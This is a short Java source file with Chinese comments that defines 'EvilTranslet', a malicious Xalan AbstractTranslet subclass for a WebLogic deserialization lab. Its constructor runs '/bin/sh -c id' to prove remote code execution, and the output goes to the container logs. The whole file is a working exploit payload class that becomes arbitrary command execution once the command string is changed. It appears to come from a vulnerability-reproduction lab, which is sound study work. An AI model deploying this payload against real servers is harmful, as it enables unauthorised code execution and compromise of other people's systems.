// 这些是 JDK 7 内置 Xalan 库实现中的内部类。
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

// 定义一个恶意的 Translet 类，继承 AbstractTranslet。
public class EvilTranslet extends AbstractTranslet {
    public EvilTranslet() {
        try {
            // 在构造方法中执行 id 命令，验证 RCE。
            // 使用 inheritIO() 将子进程的标准输出接到 WebLogic 容器日志，
            // 这样实验可以通过 docker compose logs 观察 id 的执行结果。
            new ProcessBuilder("/bin/sh", "-c", "id").inheritIO().start();
        } catch (Exception exception) {
            // 构造方法不能吞掉异常，否则 payload 触发失败时不容易定位原因。
            throw new RuntimeException(exception);
        }
    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) {
        // AbstractTranslet 要求实现转换方法。
        // 本实验只验证构造方法中的命令执行，所以这里不处理 XML 内容。
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) {
        // 同上，这是 Xalan Translet 的另一个必须实现的方法。
    }
}